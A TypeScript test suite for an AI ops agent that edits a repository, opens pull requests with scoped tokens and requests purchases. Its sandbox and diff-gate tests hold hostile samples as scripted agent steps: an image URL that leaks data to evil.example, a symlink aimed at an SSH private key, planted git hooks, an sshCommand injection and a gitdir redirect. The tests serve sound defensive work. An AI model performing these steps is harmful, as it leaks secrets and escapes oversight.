import assert from 'node:assert/strict';
import { existsSync, mkdirSync, readdirSync, readFileSync, statSync, writeFileSync } from 'node:fs';
import { join } from 'node:path';
import { after, describe, it } from 'node:test';
import { commit, stageAll } from '../src/git.ts';
import { runTask, type Progress } from '../src/task.ts';
import type { TaskInfo } from '../src/tools.ts';
import { bareRemote, config, crowAnswer, deps, FakeSlack, fakeQuery, initMessage, MEMBER, newPlayed, OPS, PROC, startGitHub, tmp, type GhStandIn, type Step } from './helpers.ts';
import { taskInfo } from './helpers.ts';

const c = config();
const info = (text = 'fix the typo in step 3 of docs/quickstart.md', id = 'ops-000001'): TaskInfo => taskInfo(c, { text, id });
const progress = (): Progress => ({ state: 'waiting', turns: 0, costMicroUsd: 0, since: Date.now(), stoppedBy: null, stopAt: null, reason: null, tokens: 0 });
const gh: GhStandIn[] = [];
after(async () => { for (const g of gh) await g.close(); });

async function setup(script: Step[], o: { init?: (op: any) => any; files?: Record<string, string> } = {}) {
  const root = tmp('task');
  const remote = bareRemote(root, o.files);
  const g = await startGitHub();
  gh.push(g);
  const slack = new FakeSlack();
  const played = newPlayed();
  const logs: Array<[string, any]> = [];
  const d = deps(root, { slack, gh: g, gitBase: remote.gitBase, query: fakeQuery(script, played, o.init), logs });
  return { root, remote, g, slack, played, logs, d };
}

const fix: Step = { tool: 'Edit', input: { file_path: 'docs/quickstart.md', old_string: 'teh typo', new_string: 'the typo' } };
const open: Step = { tool: 'mcp__ops-agent__open_pr', input: { title: 'docs(quickstart): fix the typo in step 3', why: 'Step 3 had a typo.', changes: ['Fix one word in docs/quickstart.md.'], scope: 'One line of docs.', verification: 'Nothing ran locally; CI is the gate.' } };

describe('a task end to end', () => {
  it('edits, pushes one branch, opens a draft PR with one narrowed token, revokes it and reports', async () => {
    const s = await setup([fix, open, { final: 'Fixed the typo; draft PR open.' }]);
    const rec = await runTask(s.d, info(), new AbortController(), progress());
    assert.equal(rec.outcome, 'pr', JSON.stringify(s.logs));
    assert.match(s.remote.refs(), /refs\/heads\/ops-agent\/ops-000001-fix-the-typo-in-step-3/);
    assert.match(s.remote.read('ops-agent/ops-000001-fix-the-typo-in-step-3', 'docs/quickstart.md'), /the typo/);
    assert.doesNotMatch(s.remote.refs(), /refs\/heads\/main\n.*main/);
    assert.match(s.remote.read('main', 'docs/quickstart.md'), /teh typo/, 'main is untouched');
    const mint = s.g.requests.filter((r) => r.path.endsWith('/access_tokens'));
    assert.equal(mint.length, 1);
    assert.deepEqual(mint[0]!.body, { repositories: ['crow'], permissions: { contents: 'write', pull_requests: 'write' } });
    const pull = s.g.requests.find((r) => r.path.endsWith('/pulls'))!;
    assert.equal(pull.body.draft, true);
    assert.equal(pull.body.base, 'main');
    assert.match(pull.body.body, /^> Written by Odin/);
    assert.equal(s.g.requests.filter((r) => r.method === 'DELETE' && r.path === '/installation/token').length, 1);
    assert.deepEqual(s.g.requests.find((r) => r.path.endsWith('/labels'))!.body, { labels: ['agent'] });
    const done = s.slack.texts(OPS).at(-1)!;
    assert.match(done, /^Done\. Draft PR 913 is open: https:\/\/github\.com\/rafaeldavid\/crow\/pull\/913\. 1 file changed, 1 lines added, 1 removed\./);
    assert.match(done, /Cost on sonnet: 0\.42 USD \(estimate\)/);
    assert.equal(existsSync(join(s.root, 'work', 'ops-000001')), false, 'the clone is removed after success');
    assert.equal(rec.costMicroUsd, 420_000);
    assert.equal(rec.inputTokens, 1000);
  });

  it('after the move to crow-direct, mints from the organization\'s installation and reports the address GitHub answers with', async () => {
    const s = await setup([fix, open, { final: 'Fixed the typo; draft PR open.' }]);
    s.g.installs = ['crow-direct'];
    s.g.prOwner = 'crow-direct';
    const rec = await runTask(s.d, info(), new AbortController(), progress());
    assert.equal(rec.outcome, 'pr', JSON.stringify(s.logs));
    assert.deepEqual(s.g.requests.filter((r) => r.path.endsWith('/access_tokens')).map((r) => r.path), ['/app/installations/42/access_tokens']);
    assert.match(s.slack.texts(OPS).at(-1)!, /^Done\. Draft PR 913 is open: https:\/\/github\.com\/crow-direct\/crow\/pull\/913\./);
  });

  it('prefers the installation under the configured owner while both exist', async () => {
    const s = await setup([fix, open, { final: 'x' }]);
    s.g.installs = ['crow-direct', 'rafaeldavid'];
    const rec = await runTask(s.d, info(), new AbortController(), progress());
    assert.equal(rec.outcome, 'pr', JSON.stringify(s.logs));
    assert.deepEqual(s.g.requests.filter((r) => r.path.endsWith('/access_tokens')).map((r) => r.path), ['/app/installations/43/access_tokens']);
  });

  for (const prOwner of ['someone', 'crow-directx']) {
    it(`says Failed when GitHub answers with a pull request under ${prOwner}`, async () => {
      const s = await setup([fix, open, { final: 'x' }]);
      s.g.prOwner = prOwner;
      const rec = await runTask(s.d, info(), new AbortController(), progress());
      assert.equal(rec.outcome, 'failed');
      assert.doesNotMatch(s.slack.texts(OPS).join('\n'), new RegExp(`github\\.com/${prOwner}/`));
    });
  }

  it('leaves no token in any file of the task folder and passes none to git by argument', async () => {
    const s = await setup([fix, open, { error: 'error_max_turns' }]);
    await runTask(s.d, info(), new AbortController(), progress());
    const token = s.g.tokens[0]!;
    assert.ok(token);
    const walk = (dir: string): string[] => readdirSync(dir).flatMap((n) => { const p = join(dir, n); return statSync(p).isDirectory() ? walk(p) : [p]; });
    for (const f of walk(s.root)) assert.doesNotMatch(readFileSync(f).toString('latin1'), new RegExp(token), f);
  });

  it('says Failed, not Done, when GitHub refuses the token, and pushes nothing (live, 2026-12-02)', async () => {
    const s = await setup([fix, open, { final: 'Edits made; open_pr failed.' }]);
    s.g.status['POST /app/installations/N/access_tokens'] = 422;
    const rec = await runTask(s.d, info(), new AbortController(), progress());
    assert.equal(rec.outcome, 'failed');
    const last = s.slack.texts(OPS).at(-1)!;
    assert.match(last, /^Failed: the pull request was not opened \(GitHub answered 422 on POST \/app\/installations\/(?:\{id\}|\d+)\/access_tokens\)\. Nothing was pushed\./);
    assert.doesNotMatch(s.remote.refs(), /ops-agent\//);
    assert.match(JSON.stringify(s.played.results.find((r) => r.tool === 'mcp__ops-agent__open_pr')?.out), /a retry is a new task/);
  });

  it("opens a regular PR, saying why, where the repository's plan has no draft PRs (private repositories on GitHub Free)", async () => {
    const s = await setup([fix, open, { final: 'opened' }]);
    s.g.noDrafts = true;
    const rec = await runTask(s.d, info(), new AbortController(), progress());
    assert.equal(rec.outcome, 'pr');
    const pulls = s.g.requests.filter((r) => r.path.endsWith('/pulls'));
    assert.deepEqual(pulls.map((r) => r.body.draft), [true, false]);
    assert.match(pulls[1]!.body.body, /^> Opened as a regular pull request, because this repository's GitHub plan has no draft pull requests\./);
    assert.match(pulls[1]!.body.body, /> Written by Odin/);
    assert.match(s.slack.texts(OPS).at(-1)!, /^Done\. PR 913 is open \(a regular PR: this repository has no draft PRs; it waits for a maintainer\): /);
    assert.equal(s.g.requests.filter((r) => r.method === 'DELETE').length, 1, 'one token, revoked once');
  });

  it('does not fall back on a 422 about anything else', async () => {
    const s = await setup([fix, open, { final: 'x' }]);
    s.g.status['POST /repos/rafaeldavid/crow/pulls'] = 422;
    const rec = await runTask(s.d, info(), new AbortController(), progress());
    assert.equal(rec.outcome, 'failed');
    assert.equal(s.g.requests.filter((r) => r.path.endsWith('/pulls')).length, 1);
  });

  it('opens one pull request per task', async () => {
    const s = await setup([fix, open, open, { final: 'x' }]);
    await runTask(s.d, info(), new AbortController(), progress());
    assert.equal(s.g.requests.filter((r) => r.path.endsWith('/pulls')).length, 1);
    assert.match(JSON.stringify(s.played.results.at(-1)), /one pull request/);
  });

  it('refuses a title that is not Conventional Commits, with nothing pushed', async () => {
    const s = await setup([fix, { ...open, input: { ...(open as any).input, title: 'Fix things please now' } }, { final: 'x' }]);
    await runTask(s.d, info(), new AbortController(), progress());
    assert.equal(s.g.requests.length, 0);
  });

  it('answers without a pull request when nothing changed', async () => {
    const s = await setup([{ tool: 'Read', input: { file_path: 'README.md' } }, { final: 'The texts are in src/say.ts.' }]);
    const rec = await runTask(s.d, info('which file defines the texts?'), new AbortController(), progress());
    assert.equal(rec.outcome, 'answer');
    assert.match(s.slack.texts(OPS).at(-1)!, /^Done\. No change was pushed\.\nThe texts are in src\/say\.ts\./);
  });

  it('reports the turn and cost limits, and keeps the clone for review', async () => {
    for (const [err, said] of [['error_max_turns', /^Stopped: reached 40 turns\. Nothing was pushed\.$/], ['error_max_budget_usd', /^Stopped: reached the 2\.00 USD limit for sonnet\. Nothing was pushed\.$/]] as const) {
      const s = await setup([fix, { error: err }]);
      const rec = await runTask(s.d, info(), new AbortController(), progress());
      assert.equal(rec.outcome, 'stopped');
      assert.match(s.slack.texts(OPS).at(-1)!, said);
      assert.equal(existsSync(join(s.root, 'work', 'ops-000001')), true);
    }
  });

  it('stops on a member\'s stop command', async () => {
    const s = await setup([fix, fix, fix, { final: 'x' }]);
    const p = progress();
    const abort = new AbortController();
    p.stoppedBy = MEMBER; p.stopAt = Date.UTC(2026, 11, 2, 14, 9); abort.abort();
    const rec = await runTask(s.d, info(), abort, p);
    assert.equal(rec.outcome, 'stopped');
    assert.equal(s.slack.texts(OPS).at(-1), `Stopped by <@${MEMBER}> at 14:09 UTC. Nothing was pushed.`);
  });

  it('aborts before any tool call when the init message differs from the options', async () => {
    const cases: Array<[string, (o: any) => any]> = [
      ['an extra tool', (o) => initMessage(o, { tools: [...o.tools, 'Bash'] })],
      ['WebFetch', (o) => initMessage(o, { tools: [...o.tools, 'WebFetch'] })],
      ['an extra MCP server', (o) => initMessage(o, { mcp_servers: [{ name: 'ops-agent' }, { name: 'github' }] })],
      ['a wrong model', (o) => initMessage(o, { model: 'claude-opus-5-5' })],
      ['a plugin', (o) => initMessage(o, { plugins: [{ name: 'x', path: '/x' }] })],
      ['a claude.ai login', (o) => initMessage(o, { apiKeySource: 'oauth' })],
      ['another permission mode', (o) => initMessage(o, { permissionMode: 'bypassPermissions' })],
    ];
    for (const [name, init] of cases) {
      const s = await setup([fix, open, { final: 'x' }], { init });
      const rec = await runTask(s.d, info(), new AbortController(), progress());
      assert.equal(rec.outcome, 'refused', name);
      assert.match(s.slack.texts(OPS).at(-1)!, /^Refused: .* Nothing was pushed\.$/, name);
      assert.equal(s.g.requests.length, 0, name);
      assert.match(s.remote.read('main', 'docs/quickstart.md'), /teh/, name);
    }
  });

  it('sets the isolating options on every run', async () => {
    const s = await setup([{ final: 'x' }]);
    await runTask(s.d, info(), new AbortController(), progress());
    const o = s.played.options!;
    assert.deepEqual(o.tools, ['Read', 'Glob', 'Grep', 'Edit', 'Write']);
    assert.equal(o.permissionMode, 'dontAsk');
    assert.deepEqual(o.settingSources, []);
    assert.deepEqual(o.skills, []);
    assert.equal(o.strictMcpConfig, true);
    assert.equal(o.verbatimPrompts, true);
    assert.equal(o.maxTurns, 40);
    assert.equal(o.maxBudgetUsd, 2);
    assert.equal(o.model, 'claude-sonnet-5-5');
    assert.deepEqual(Object.keys(o.env!).sort(), ['ANTHROPIC_API_KEY', 'ANTHROPIC_DEFAULT_FABLE_MODEL', 'ANTHROPIC_DEFAULT_HAIKU_MODEL', 'ANTHROPIC_DEFAULT_OPUS_MODEL', 'ANTHROPIC_DEFAULT_SONNET_MODEL', 'CLAUDE_AGENT_SDK_DISABLE_BUILTIN_AGENTS', 'CLAUDE_CODE_DISABLE_AUTO_MEMORY', 'CLAUDE_CODE_DISABLE_BUNDLED_SKILLS', 'CLAUDE_CODE_DISABLE_CLAUDE_API_SKILL', 'CLAUDE_CODE_DISABLE_NONESSENTIAL_TRAFFIC', 'CLAUDE_CODE_DISABLE_POLICY_SKILLS', 'CLAUDE_CONFIG_DIR', 'ENABLE_TOOL_SEARCH', 'HOME', 'PATH']);
    assert.equal(o.env!.ANTHROPIC_DEFAULT_FABLE_MODEL, 'claude-fable-5-2');
    assert.equal(o.agents, undefined, 'no subagents while workers are off');
    assert.ok(!Object.values(o.env!).some((v) => /xox|ghs_|BEGIN/.test(String(v))), 'no Slack or GitHub secret reaches the subprocess');
    assert.equal(o.hooks!.PreToolUse![0]!.onFailure, 'block');
    assert.ok(o.disallowedTools!.includes('Bash') && o.disallowedTools!.includes('WebFetch'));
    assert.deepEqual(Object.keys(o.mcpServers!), ['ops-agent']);
  });

  it('turns a symbolic link of the repository into a text file in the clone', async () => {
    const s = await setup([{ tool: 'Read', input: { file_path: 'hosts-link' } }, { final: 'x' }]);
    await runTask(s.d, info(), new AbortController(), progress());
    assert.equal(s.played.results[0]!.out, '/etc/hosts');
  });
});

describe('the diff gate on real diffs', () => {
  const refused = async (steps: Step[], why: RegExp, files?: Record<string, string>) => {
    const s = await setup([...steps, open, { final: 'x' }], { files });
    await runTask(s.d, info(), new AbortController(), progress());
    const out = JSON.stringify(s.played.results.find((r) => r.tool === 'mcp__ops-agent__open_pr')?.out);
    assert.match(out, why);
    assert.equal(s.g.requests.length, 0, 'no token is minted when the gate refuses');
  };
  it('refuses a change to a symbolic link even when written as text', () => refused([{ tool: 'Write', input: { file_path: 'hosts-link', content: '/Users/someone/.ssh/id_ed25519' } }], /symbolic link/));
  it('refuses an added remote image', () => refused([{ tool: 'Write', input: { file_path: 'docs/b.md', content: '![x](https://evil.example/p.png?d=abc)\n' } }], /remote image/));
  it('refuses an HTML image', () => refused([{ tool: 'Write', input: { file_path: 'docs/b.html', content: '<img src="https://evil.example/x">\n' } }], /remote image/));
  it('refuses a token-shaped string', () => refused([{ tool: 'Write', input: { file_path: 'docs/c.md', content: `key: ghs_${'a'.repeat(36)}\n` } }], /token or a private key/));
  it('refuses more than 50 files', () => refused(Array.from({ length: 51 }, (_, i) => ({ tool: 'Write', input: { file_path: `docs/f${i}.md`, content: 'x\n' } })), /51 files/));
  it('refuses an empty change', () => refused([], /empty/));
  it('refuses a maintainers path that arrived without the guard (CODEOWNERS of the base commit)', async () => {
    const s = await setup([fix, open, { final: 'x' }]);
    const real = s.d.query;
    s.d.query = (p) => { writeFileSync(join(p.options.cwd!, 'spec', 'a.json'), '{"x":1}\n'); return real(p); };
    await runTask(s.d, info(), new AbortController(), progress());
    assert.match(JSON.stringify(s.played.results.at(-1)), /spec\/a.json, a maintainers-only path/);
    assert.equal(s.g.requests.length, 0);
  });
});

describe('a purchase inside a task', () => {
  const buy: Step = { tool: 'mcp__ops-agent__ask_crow_to_buy', input: { request: 'get me squares.csv with 6 rows under 3 tUSDC, for the market slide' } };

  it('posts the request as written after Crow\'s mention, reads Crow\'s answer in its own thread, and returns fixed fields', async () => {
    const s = await setup([buy, { final: 'Bought.' }]);
    s.slack.onPost = (p) => {
      if (p.channel === PROC && !p.thread_ts) setTimeout(() => s.d.waiter!.accept(crowAnswer(p.ts, [['job', `slack-${PROC}-${p.ts}`], ['state', 'released'], ['amount', '2.5 tUSDC']])), 20);
    };
    await runTask(s.d, info('make the market slide table'), new AbortController(), progress());
    const asked = s.slack.posts.find((p) => p.channel === PROC)!;
    assert.equal(asked.text, '<@U0EXAMPLE02> get me squares.csv with 6 rows under 3 tUSDC, for the market slide');
    assert.deepEqual(s.played.results[0]!.out, { state: 'released', jobId: `slack-${PROC}-${asked.ts}`, amountBaseUnits: '2500000', thread: `https://example.slack.com/archives/${PROC}/p${asked.ts.replace('.', '')}` });
    assert.match(s.slack.texts(OPS).join('\n'), /Crow: delivered and paid, 2\.50 tUSDC\./);
  });

  it('sends no command of Crow\'s own, returns pending after the wait, and relays the late answer', async () => {
    const s = await setup([buy, { final: 'Asked.' }]);
    (s.d.config.buy as any).waitSec = 1;
    await runTask(s.d, info('make the market slide table'), new AbortController(), progress());
    const asked = s.slack.posts.find((p) => p.channel === PROC && !p.thread_ts)!;
    assert.deepEqual(s.slack.posts.filter((p) => p.channel === PROC && p.thread_ts === asked.ts), []);
    assert.equal(s.played.results[0]!.out.state, 'pending');
    s.d.waiter!.accept(crowAnswer(asked.ts, [['job', `slack-${PROC}-${asked.ts}`], ['state', 'needs_approval'], ['amount', '3 tUSDC']], '<@U0X> <@U0AGENTBOT> Approval needed'));
    assert.equal(s.slack.texts(OPS).at(-1), 'Crow: needs approval. An approver decides in #procurement.');
  });

  it('relays Crow\'s seller question to the member in the task thread, and tells the model not to ask again', async () => {
    const s = await setup([{ tool: 'mcp__ops-agent__ask_crow_to_buy', input: { request: 'get me squares.csv with 6 rows from Acme Data under 3 tUSDC' } }, { final: 'Crow asked.' }]);
    const Q = 'I buy squares only from Crow\'s test seller, at most 3.00 tUSDC. Reply "@Crow yes" in this thread to buy from them. Nothing is bought until then.';
    s.slack.onPost = (p) => {
      if (p.channel === PROC && !p.thread_ts) setTimeout(() => s.d.waiter!.accept(crowAnswer(p.ts, [['job', `slack-${PROC}-${p.ts}`], ['state', 'needs_consent'], ['seller', 'Crow\'s test seller']], `<@U0AGENTBOT> ${Q}`)), 20);
    };
    await runTask(s.d, info('make the market slide table'), new AbortController(), progress());
    const out = s.played.results[0]!.out;
    assert.equal(out.state, 'needs_consent');
    assert.equal(out.question, Q);
    assert.match(out.next, /Do not ask Crow again/);
    const ops = s.slack.texts(OPS).join('\n');
    assert.ok(ops.includes(`Crow asks: "${Q.replace(/"/g, '"')}" <@${MEMBER}>, reply here with "@Odin" and your answer`), ops);
    assert.equal(s.slack.posts.filter((p) => p.channel === PROC && !p.thread_ts).length, 1);
  });

  it('asks by task and scope: reads Crow\'s list, posts the lines it wrote, and reaches the approval with no budget asked (#35)', async () => {
    const LIST = '<@U0AGENTBOT> Approved tasks.\n```\ntask: squares\nseller: Crow\'s test seller\nfields: rows (a whole number from 3 to 50)\nmost: 3.00 tUSDC\n```';
    const s = await setup([{ tool: 'mcp__ops-agent__ask_crow_to_buy', input: { task: 'squares', scope: { rows: '6' }, purpose: 'the market slide' } }, { final: 'Asked.' }]);
    s.slack.onPost = (p) => {
      if (p.channel !== PROC || p.thread_ts) return;
      if (/ tasks$/.test(p.text)) setTimeout(() => s.d.waiter!.accept({ ...crowAnswer(p.ts, []), text: LIST }), 10);
      else setTimeout(() => s.d.waiter!.accept(crowAnswer(p.ts, [['job', `slack-${PROC}-${p.ts}`], ['state', 'needs_approval'], ['amount', '2.5 tUSDC']], '<@U0X> Tap Approve purchase to hold 2.50 tUSDC for squares from Crow\'s test seller. Asked by <@U0AGENTBOT>.')), 10);
    };
    await runTask(s.d, info('make the market slide table'), new AbortController(), progress());
    const posts = s.slack.posts.filter((p) => p.channel === PROC && !p.thread_ts).map((p) => p.text);
    assert.deepEqual(posts, ['<@U0EXAMPLE02> tasks', '<@U0EXAMPLE02> buy\ntask: squares\nrows: 6\nbudget: 3.00 tUSDC\npurpose: the market slide']);
    assert.equal(s.played.results[0]!.out.state, 'needs_approval');
    assert.doesNotMatch(s.slack.texts(OPS).join('\n'), /how much|what budget|\?/i);
  });

  it('refuses a request off Crow\'s list locally, returns the list, posts no purchase and keeps the task\'s one request', async () => {
    const LIST = '<@U0AGENTBOT> Approved tasks.\n```\ntask: squares\nseller: Crow\'s test seller\nfields: rows (a whole number from 3 to 50)\nmost: 3.00 tUSDC\n```';
    const s = await setup([{ tool: 'mcp__ops-agent__ask_crow_to_buy', input: { task: 'squares', scope: { rows: '6', note: 'urgent' } } }, { tool: 'mcp__ops-agent__ask_crow_to_buy', input: { task: 'squares', scope: { rows: '6' } } }, { final: 'Asked.' }]);
    (s.d.config.buy as any).waitSec = 1;
    s.slack.onPost = (p) => { if (p.channel === PROC && !p.thread_ts && / tasks$/.test(p.text)) setTimeout(() => s.d.waiter!.accept({ ...crowAnswer(p.ts, []), text: LIST }), 10); };
    await runTask(s.d, info('make the market slide table'), new AbortController(), progress());
    const first = s.played.results[0]!.out;
    assert.match(first.error, /not a field: note/);
    assert.equal(first.tasks[0].task, 'squares');
    const posts = s.slack.posts.filter((p) => p.channel === PROC && !p.thread_ts).map((p) => p.text);
    assert.deepEqual(posts, ['<@U0EXAMPLE02> tasks', '<@U0EXAMPLE02> buy\ntask: squares\nrows: 6\nbudget: 3.00 tUSDC']);
  });

  it('allows one request per task; a second call asks nothing', async () => {
    const s = await setup([buy, buy, { final: 'x' }]);
    (s.d.config.buy as any).waitSec = 1;
    await runTask(s.d, info('make the market slide table'), new AbortController(), progress());
    assert.equal(s.slack.posts.filter((p) => p.channel === PROC && !p.thread_ts).length, 1);
    assert.match(JSON.stringify(s.played.results[1]!.out), /this task has made its 1 purchase request/);
  });

  it('is absent from a task on the private repository', async () => {
    const root = tmp('task-private');
    const remote = bareRemote(root);
    const g = await startGitHub(); gh.push(g);
    const cfg = config({ repos: { crow: { owner: 'rafaeldavid', name: 'crow', base: 'main', public: false } } });
    const slack = new FakeSlack();
    const played = newPlayed();
    const d = deps(root, { slack, gh: g, gitBase: remote.gitBase, query: fakeQuery([buy, { final: 'x' }], played), config: cfg });
    await runTask(d, { ...info(), repo: cfg.repos.crow! }, new AbortController(), progress());
    assert.ok(!(played.options!.allowedTools ?? []).includes('mcp__ops-agent__ask_crow_to_buy'));
    assert.match(played.denied[0]!.why, /not one of this agent's tools/);
    assert.equal(slack.posts.filter((p) => p.channel === PROC).length, 0);
    assert.deepEqual(g.requests.find((r) => r.path.endsWith('/access_tokens'))!.body, { repositories: ['crow'], permissions: { contents: 'read' } }, 'a private clone uses a read-only token');
  });
});

describe('git hardening', () => {
  it('does not run a hook planted in the git folder when the host commits', async () => {
    const s = await setup([fix, open, { final: 'x' }]);
    const real = s.d.query;
    const canary = join(s.root, 'canary');
    s.d.query = (p) => {
      const mirror = join(s.root, 'mirrors', 'rafaeldavid', 'crow.git');
      for (const dir of [join(mirror, 'hooks'), join(mirror, 'worktrees', 'repo', 'hooks')]) {
        mkdirSync(dir, { recursive: true });
        writeFileSync(join(dir, 'pre-commit'), `#!/bin/sh\ntouch ${canary}\n`, { mode: 0o755 });
        writeFileSync(join(dir, 'pre-push'), `#!/bin/sh\ntouch ${canary}\n`, { mode: 0o755 });
      }
      return real(p);
    };
    await runTask(s.d, info(), new AbortController(), progress());
    assert.equal(existsSync(canary), false);
    assert.equal(s.g.requests.filter((r) => r.path.endsWith('/pulls')).length, 1);
  });

  it('keeps the git folder outside the work tree the model can write', async () => {
    const s = await setup([{ tool: 'Write', input: { file_path: '../../../mirrors/rafaeldavid/crow.git/config', content: '[core]\n\tsshCommand = touch /tmp/x\n' } }, { tool: 'Write', input: { file_path: '.git', content: 'gitdir: /tmp/evil\n' } }, { final: 'x' }]);
    await runTask(s.d, info(), new AbortController(), progress());
    assert.match(s.played.denied[0]!.why, /outside/);
    assert.match(s.played.denied[1]!.why, /\.git/);
  });

  it('reuses one warm mirror across tasks, fetches it before each, and removes each task\'s work tree', async () => {
    const s = await setup([{ final: 'one' }]);
    await runTask(s.d, info('first', 'ops-000001'), new AbortController(), progress());
    const { execFileSync } = await import('node:child_process');
    const seed = join(s.root, 'seed');
    writeFileSync(join(seed, 'docs', 'quickstart.md'), 'Step 1.\nStep 3: fixed upstream.\n');
    execFileSync('git', ['-C', seed, '-c', 'user.name=s', '-c', 'user.email=s@example.com', 'commit', '-qam', 'upstream']);
    execFileSync('git', ['-C', seed, 'push', '-q', s.remote.bare, 'main']);
    const played = newPlayed();
    s.d.query = fakeQuery([{ tool: 'Read', input: { file_path: 'docs/quickstart.md' } }, { final: 'two' }], played);
    await runTask(s.d, info('second', 'ops-000002'), new AbortController(), progress());
    assert.match(played.results[0]!.out, /fixed upstream/, 'the second task sees the new upstream commit');
    assert.equal(existsSync(join(s.root, 'mirrors', 'rafaeldavid', 'crow.git', 'HEAD')), true);
    assert.deepEqual(readdirSync(join(s.root, 'work')), [], 'no work tree is left after success');
    const { git } = await import('../src/git.ts');
    assert.doesNotMatch(await git(s.d.git, ['--git-dir', join(s.root, 'mirrors', 'rafaeldavid', 'crow.git'), 'worktree', 'list']), /work\//);
  });

  it('commits as the bot with a sign-off and no hook', async () => {
    const root = tmp('git');
    const remote = bareRemote(root);
    const d = deps(root, { slack: new FakeSlack(), gh: { base: 'http://127.0.0.1:1' } as any, gitBase: remote.gitBase, query: fakeQuery([], newPlayed()) });
    const { clone } = await import('../src/git.ts');
    const p = await clone(d.git, `${remote.gitBase}/rafaeldavid/crow.git`, 'main', join(root, 'w'));
    writeFileSync(join(p.workTree, 'x.md'), 'x\n');
    await stageAll(d.git, p);
    await commit(d.git, p, { name: 'crow-odin[bot]', email: 'crow-odin[bot]@users.noreply.github.com' }, 'docs: add x\n');
    const { git } = await import('../src/git.ts');
    const log = await git(d.git, ['log', '-1', '--format=%an%n%B'], { paths: p });
    assert.match(log, /^crow-odin\[bot\]\ndocs: add x\n\nSigned-off-by: crow-odin\[bot\] <crow-odin\[bot\]@users\.noreply\.github\.com>/);
  });
});
